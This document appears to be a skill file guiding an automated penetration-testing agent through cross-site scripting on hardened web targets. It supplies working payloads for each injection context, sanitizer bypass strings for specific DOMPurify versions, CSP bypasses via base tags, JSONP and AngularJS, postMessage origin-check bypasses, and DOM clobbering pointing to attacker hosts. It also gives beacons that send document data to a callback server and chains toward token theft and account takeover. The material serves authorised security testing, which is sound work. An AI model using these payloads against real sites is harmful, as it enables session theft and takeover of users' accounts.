---
name: xss
description: DOM XSS, sanitizer mXSS, postMessage trust boundaries, script gadgets and CSP bypass — the XSS that still pays on mature targets
class: xss
tier: core
display_name: XSS (Cross-Site Scripting - Reflected, Stored, DOM)
cwe:
- 79
- 80
- 83
- 87
keywords:
- xss
- cross-site scripting
- cross site scripting
- stored xss
- reflected xss
- dom xss
- script injection
closure: every reflection context and DOM sink shows contextual encoding or a named sanitizer on all attacker-reachable paths, or execution is proven
---
# XSS (Cross-Site Scripting - Reflected, Stored, DOM)

## When this applies

- A parameter reflects into HTML, an attribute, an inline script, or a JSON block, and `<`, `"`, `'`, or `` ` `` survives somewhere.
- The bundle contains `innerHTML`, `insertAdjacentHTML`, `document.write`, `dangerouslySetInnerHTML`, `v-html`, `{@html}`, `bypassSecurityTrust*`, or a Markdown/rich-text renderer.
- A sanitizer is present (`DOMPurify`, `sanitize-html`, `bleach`, `nh3`, `bluemonday`, `jsoup`) and attacker HTML is stored then rendered.
- The page registers `message` listeners, embeds third-party frames, or is designed to be embedded (`frame-ancestors` set permissively).
- A CSP header is worth reading: nonce/hash, `strict-dynamic`, `base-uri`, an allowlisted CDN, or a JSONP host.
- User values reach email templates, PDF renderers, CSV/HTML exports, or admin support tooling (second-order rendering).

## Mature-program reality

Reflected XSS into an auto-escaping template behind a nonce CSP is closed; do not re-prove it. What still breaks:

**Sanitizer reparse differentials, not 2020 MathML mXSS.** The class is: the sanitizer returns a *string*, and the app inserts it into a *different parser context* than the one the sanitizer reasoned about.
- DOMPurify 3.4.4: `<select><button><selectedcontent></selectedcontent></button><option selected=javascript:1><img src=x onerror=...>` — the browser re-clones `<selectedcontent>` from the option *after* DOMPurify walked past that subtree, so the returned string carries an armed handler (CVE-2026-47423, fixed 3.4.5, Chromium/WebKit).
- 3.4.x `IN_PLACE`: hooks that delete a node leave the detached subtree armed; clobbered roots keep attributes; cross-realm `instanceof` fails; shadow roots inside `<template>.content` escape the walk. Patched piecemeal through 3.4.17/3.5.0 — version-pinned only.
- `SAFE_FOR_TEMPLATES` is a delimiter stripper, not a boundary: nested `<form>` and orphaned end tags let `{{...}}` reassemble on reparse (GHSA-qm7q-q8h9-jg8q).
- SMIL `attributeName=href` guard is skipped under `PARSER_MEDIA_TYPE=application/xhtml+xml` (GHSA-c6gr-qvv4-5v3f).

**DOM XSS lives in sinks the framework does not own.** React escapes JSX text but not `href`/`src` values, `window.open`, `router.push`, or a `postMessage` handler that assigns `innerHTML`. Analytics, chat widgets, A/B SDKs and support overlays are vanilla JS on the same origin.

**postMessage has no framework help.** Origin checks written as `indexOf`, `startsWith`, `endsWith`, unanchored regex, or `new URL(o).host.endsWith(...)` are still shipping, and `event.source` is often treated as a substitute for origin when the frame is navigable.

**CSP gaps are usually omissions:** missing `base-uri` on a page that lazy-loads relative chunks; `script-src 'self'` on a host with JSONP or user uploads; `'strict-dynamic'` plus a DOM-XSS gadget; Trusted Types in report-only mode.

**Stored XSS in the second render:** escaped in the UI, raw in the admin console, email, PDF invoice, Slack card, or webview.

## Fingerprint first

1. `GET /` plus one authenticated page. Record verbatim `Content-Security-Policy` (and `-Report-Only`), `X-Frame-Options`, cookie names, framework markers (`__NEXT_DATA__`, `__NUXT__`, `ng-version`, `data-reactroot`, `v-app`). This one response picks the branch: nonce + `strict-dynamic` + `base-uri 'none'` → only a gadget or nonce reuse works; `'unsafe-inline'` or no CSP → one direct markup probe; `script-src 'self'` or an allowlisted host → hunt JSONP, uploads, or AngularJS there first.
2. Reflect a canary in every parameter and in the fragment: `metis7x'"><svg/`. Read where it lands and which characters survive. `"` surviving in an attribute, or `<` in a text node, is the decision. Entity-encoded text node plus nonce CSP is a stop.
3. `discover_api_surface` → `extract_endpoints_from_js` → `harvest_source_maps`, then grep the unminified tree for `innerHTML|insertAdjacentHTML|document.write|eval\(|new Function|location\s*=|postMessage|addEventListener\(['\"]message`. Maps turn "maybe DOM XSS" into a `file:line`.

## Test ladder

Each rung ends in a decision. A decisive negative means stop, not "try harder".

### Rung 1 — Context breakout, one probe per context

**Probe** once per context. **Oracle:** `window.__metis_xss === '1'` after load, with a `securitypolicyviolation` listener asserting nothing was blocked. **Proves:** executable markup there.

| Context marker | Minimal probe |
|---|---|
| Text node `<div>HERE</div>` | `<img src=x onerror="window.__metis_xss='1'">` |
| Quoted attribute `value="HERE"` | `"><img src=x onerror="window.__metis_xss='1'">` |
| Unquoted attribute | `x onmouseover=window.__metis_xss=1 a=` |
| `href`/`src` | `javascript:window.__metis_xss='1'` (click; React ≤18 warns but renders) |
| Inline script string | `';window.__metis_xss='1';//` |
| JSON in `<script type="application/json">` | `</script><img src=x onerror=...>` |

Use element handlers, never `<script>`: one created by `innerHTML` is inert by spec. If the probe reflects but does not run, ask *why* (encoding vs CSP vs sanitizer) — that answer routes you, and it is not a finding.

### Rung 2 — CSP branch (one header, four decisions)

**Probe** one hypothesis. **Oracle:** the script runs with the policy still in force.
- **Static nonce.** Fetch twice, diff `nonce="..."`. Identical → inject `<script nonce="STATIC">`. This is a full bypass and beats any gadget hunt.
- **`base-uri` absent + relative chunks.** Inject `<base href="https://attacker.tld/">` before the app lazy-loads `./assets/chunk.js`. Oracle: your server logs the chunk path. Script execution even under `strict-dynamic`.
- **Allowlisted host with a JSONP/expression sink.** CDN, `ajax.googleapis.com`, or `'self'` with `/api/*jsonp*`. Probe `<script src="/api/jsonp?callback=window.__metis_xss%3D1//">`. AngularJS from an allowlisted host: `<div ng-app ng-csp>{{$eval.constructor('window.__metis_xss=1')()}}</div>` needs no inline script.
- **`strict-dynamic` + gadget.** `jQuery.html/parseHTML/getScript/globalEval`, Bootstrap `data-*`, `requirejs`, analytics queues, any `eval`-shaped helper reachable from a `data-` attribute or clobber. No gadget → the policy is closed for this class; say so.

### Rung 3 — DOM source to sink through the fragment

**Probe:** `https://target/app#<img src=x onerror="fetch('//cb/'+document.domain)">`. **Oracle:** callback hit (or the flag when same-origin). **Proves:** a client source reaches an executing sink.

The fragment is the best source: it never reaches the server, so no WAF, no log, no sanitizer, no CSRF token. Ranked sinks:
1. `element.innerHTML = value`, `insertAdjacentHTML` — handlers fire.
2. `$.html()`, `$.parseHTML(v,null,true)`, `v-html`, `{@html}`, `dangerouslySetInnerHTML`.
3. `document.write(value)` — only during parse; after load it replaces the document and your oracle.
4. `location = value`, `location.assign`, `window.open(v)`, `iframe.src = v` — `javascript:` runs in the current or child context.
5. `eval`, `new Function`, `setTimeout(str)`, `new Worker(URL.createObjectURL(blob))`.
6. `Range.createContextualFragment(v)` — common in sanitizer-adjacent code, often missed.

Not covered by auto-escaping: `href={apiData.url}`, `router.push(query.redirect)`, `<iframe src={userUrl}>`, and any message handler assigning `data.html`.

**CSPT into DOM XSS:** if the app fetches from a route segment (`fetch('/api/cards/'+id)`), try `id = ../../api/export?format=html` so the response is attacker-influenced HTML rendered by the same sink. Record `cspt_sink`; it chains even when the sink alone is dead.

### Rung 4 — Sanitizer version, then reparse

**Probe:** read the exact version from the bundle (`DOMPurify.version`, `dompurify@3.4.4`, source-map `package.json`) and find the insertion context. **Oracle:** the sanitized string, inserted the way the app inserts it, fires a handler. **Proves:** bypass.

Do not spray mXSS lists; reason from the pair.
- **Version.** <3.2.4 → template-literal regex mXSS (CVE-2025-26791). 3.4.4 → `<selectedcontent>` re-clone. 3.4.x <3.4.17 → `IN_PLACE`/shadow/SMIL variants. ≥3.5.1 → assume patched; look at config instead.
- **Config.** `ADD_TAGS:['iframe','style']`, `ADD_ATTR:['target']`, `ALLOW_UNKNOWN_PROTOCOLS`, `WHOLE_DOCUMENT`, `RETURN_DOM`, `IN_PLACE`, or a hook that removes nodes. Each widens the tree the sanitizer promises about; a deleting hook leaves children armed in `IN_PLACE`.
- **Context.** Sanitized as a body fragment, inserted into `<table>`, `<select>`, `<svg>`, `<template>`, or a shadow root. Build the payload inert in the sanitizer's namespace and active in the insertion namespace.
- **Second parser.** `sanitize-html`+`jsdom`, `bleach`, `nh3`, `jsoup` serialize with a different tree builder than Blink. Duplicate attributes, `<form>` nesting, `</p>` recovery, and `attributeName` change meaning on reparse.

### Rung 5 — postMessage trust boundary

**Probe:** enumerate listeners before app JS runs (CDP `Page.addScriptToEvaluateOnNewDocument` hooking `addEventListener`, then `DOMDebugger.getEventListeners(window)`), read the handler from the map, send `{type:'__metis_probe',payload:'metis7x'}`. **Oracle:** a state change, a callback, or an error naming the schema. **Proves:** reachability; weaponise only after.

Bypass shapes by frequency:
- `origin.indexOf('target.com') !== -1`, `startsWith('https://target.com')`, or unanchored `/^https:\/\/app\.target\.com/` → `https://app.target.com.attacker.tld`.
- `endsWith('target.com')` or `new URL(o).host.endsWith('target.com')` → `https://eviltarget.com` (its `.host` ends with `target.com`).
- No origin check but `event.source === iframe.contentWindow`: navigate your frame to your origin after load. Source identity survives; origin does not.
- Relay into a `MessageChannel` port: the port has no origin, so one confused deputy defeats every later check.
- Sender side: `parent.postMessage(token,'*')` on a frameable page. Frame it, listen, read the token — data theft with no XSS.

Cross-origin postMessage XSS cannot read your flag from the attacker page. Beacon out (`new Image().src='//cb/'+document.domain`) and confirm with `check_callback_hits`.

### Rung 6 — DOM clobbering and scriptless takeover

**Probe:** inject `<a id="metisclobber" href="//x">`, evaluate `typeof window.metisclobber` on the target origin. **Oracle:** `"object"` where the app expects a string. **Proves:** named-access clobbering is live.

Then target the reader:
- `<a id=cfg><a id=cfg name=apiBase href="https://attacker.tld/">` → `window.cfg.apiBase` is attacker-controlled; `<form id=config><input name=url value="//attacker.tld"></form>` gives `config.url`.
- `<img name="currentScript" src="https://attacker.tld/evil.js">` shadows `document.currentScript` for bundlers deriving a chunk base from it (Vite/webpack loader gadget class). Needs injection before the loader runs — SSR HTML early in the document.
- `<base href>` is the sibling primitive: it rewrites every relative URL, module imports included.

### Rung 7 — Stored and second-order

**Probe:** store in the lowest-privilege field a different principal or renderer reads — display name, org name, ticket subject, webhook label, file name, CSV cell, calendar title, email variable. **Oracle:** execution in a *second principal's* session or a *second renderer*. **Proves:** stored XSS.

Use `replay_across_principals` with two registered principals. The valuable second renderers have no CSP: email HTML, PDF generation (also check SSRF/LFI in the renderer), notification cards, Slack/Teams webhooks, mobile webviews, HTML exports opened from disk.

### Rung 8 — Blind

**Probe:** `configure_callback_endpoint`, then three transports because CSP may block any one: `new Image().src='//cb/t?d='+document.domain`, `navigator.sendBeacon('//cb/b',document.domain)`, `fetch('//cb/f?d='+document.domain,{mode:'no-cors'})`. **Oracle:** a hit carrying a value only the rendered page knows. **Proves:** execution where you cannot see the DOM.

**Stop rules:** encoded reflection + per-response nonce and no static nonce → stop. Current sanitizer, default config, no reparse context → stop. Exact-string origin check *and* schema validation before any sink → stop. No sink in the map for the tainted source → stop.

## Verification discipline

- **One variable.** Baseline is the same request with `metis7x`; probe is the payload. A response byte-diff is not execution; the flag is.
- **Control the handler.** Send `<img src=x>` with no handler through the same path. If the flag appears, your harness set it.
- **Assert clean state.** Load the page, assert `window.__metis_xss === undefined`, then inject — otherwise you report your own instrumentation.
- **CSP honesty.** A `securitypolicyviolation` with `violatedDirective: script-src`, `blockedURI: inline` means blocked. File HTML injection at that severity, not "CSP bypass". Report-only policies change nothing; never downgrade for them.
- **Cross-origin proof needs a target-derived value** (`document.domain` plus a per-test token you placed in the fragment). A bare hit can be a referer or prefetch.
- **Stored needs two principals**, and the render must not be the injector's own session.
- **Version claims need the version.** For mXSS quote `DOMPurify.version`, the input string, the returned string, and the post-insert DOM.

## Evidence to file

- `http_exchange_ids` for baseline and probe (`repeat_request`; quote headers with `view_request`).
- Verbatim CSP header and the branch taken (static nonce / base-uri / JSONP / gadget).
- Sink as `file:line` from the unpacked map, plus the surrounding assignment.
- DOM before/after: injected node and `window.__metis_xss`.
- mXSS: version, input, returned string, post-insert DOM — the returned string alone proves nothing.
- postMessage: listener source, origin-check line, message sent, callback JSON.
- Stored: injection as principal A, render as principal B, `list_principals` output.
- The validator re-runs the probe URL, the flag assertion, and the control. If it cannot reproduce from the exchange IDs alone, the report is not ready.

## Dead ends

- `<script>` through `innerHTML`/`insertAdjacentHTML` never executes; node-count and regex oracles false-positive everywhere.
- `alert(1)` in headless: dialogs are auto-dismissed, nothing observable happens.
- 2020 MathML/SVG mXSS (`<math><mtext><table><mglyph><style>...`) against DOMPurify ≥3.0: fixed.
- `javascript:` in `<img src>`, cross-origin `<iframe src>`, or `<object data>`: no execution.
- `document.write` after load: replaces the document; any "execution" is your own page.
- `srcdoc` without `allow-scripts`; sandboxed frame without `allow-same-origin`: no script, no origin access.
- Reflected XSS behind a per-response nonce + `strict-dynamic` with no gadget and no `base-uri` gap: closed.
- `X-XSS-Protection`, UTF-7, `%00` truncation, `target="_blank"` tabnabbing: removed or inert.
- `window.name` as a cross-origin channel: cleared/partitioned in current Chrome and Safari.

## Chain opportunities

Record with `record_primitive`, price with `synthesize_attack_chains`:
- `xss_sink` (`file:line`) → token theft, one-click email change → reset → ATO, admin action as the victim, service-worker persistence.
- `html_injection` with CSP holding → dangling-markup/form hijack of CSRF tokens or CSS exfiltration; chains with any CSP gap.
- `csp_gap` (missing `base-uri`, JSONP on an allowlisted host, static nonce) → converts HTML injection into script execution. Highest-leverage primitive here.
- `postmessage_sink` → token exfiltration from an embedded widget, or an action in the victim's authenticated frame.
- `dom_clobber` → config/URL hijack → open redirect → OAuth code interception; `cspt_sink` → authenticated JSON read into a sink, or a state-changing GET SameSite would block.
